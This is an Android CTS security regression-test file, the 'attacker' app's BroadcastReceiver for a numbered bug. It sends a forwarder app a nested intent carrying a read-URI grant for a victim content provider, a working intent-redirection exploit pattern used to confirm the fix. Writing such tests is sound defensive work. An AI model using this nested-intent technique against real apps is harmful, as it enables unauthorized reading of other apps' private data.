/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.bug_477024345.attacker;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.SystemClock;
import android.util.Log;

public class TriggerReceiver extends BroadcastReceiver {
    private static final String TAG = "Bug_477024345_Attacker";

    @Override
    public void onReceive(Context context, Intent intent) {
        Log.d(TAG, "onReceive() called with intent: " + intent);

        if ("android.security.cts.bug_477024345.action.TRIGGER_BROADCAST".equals(intent.getAction())) {
            Log.d(TAG, "Triggering broadcast to App B");

            // Send confirmation broadcast back to test driver
            Intent confirmIntent = new Intent("android.security.cts.bug_477024345.action.RECEIVER_A_RUN");
            context.sendBroadcast(confirmIntent);
            Log.d(TAG, "Confirmation broadcast sent from receiver A");

            final PendingResult result = goAsync();
            new Thread(() -> {
                try {
                    // First, start Forwarder app's activity to bring it to foreground
                    Intent startForwarderIntent = new Intent();
                    startForwarderIntent.setClassName("android.security.cts.bug_477024345.forwarder", "android.security.cts.bug_477024345.forwarder.IndexActivity");
                    startForwarderIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    context.startActivity(startForwarderIntent);

                    Log.d(TAG, "Waiting 1 second before sending broadcast to App B");
                    SystemClock.sleep(1000);

                    Intent forwardIntent = new Intent("android.security.cts.bug_477024345.action.FORWARD");
                    forwardIntent.setClassName("android.security.cts.bug_477024345.forwarder", "android.security.cts.bug_477024345.forwarder.LaunchReceiver");
                    forwardIntent.addFlags(Intent.FLAG_RECEIVER_FOREGROUND);

                    Bundle extras = new Bundle();
                    extras.putString("callingPackage", context.getPackageName());

                    Intent nestedIntent = new Intent(context, IndexActivity.class);
                    nestedIntent.setData(Uri.parse("content://android.security.cts.bug_477024345.victim.provider"));
                    nestedIntent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);

                    extras.putParcelable("nested", nestedIntent);
                    forwardIntent.putExtras(extras);

                    context.sendBroadcast(forwardIntent);
                    Log.d(TAG, "Broadcast sent to App B");
                } catch (Exception e) {
                    Log.e(TAG, "Error in async task", e);
                } finally {
                    result.finish();
                }
            }).start();
        }
    }
}
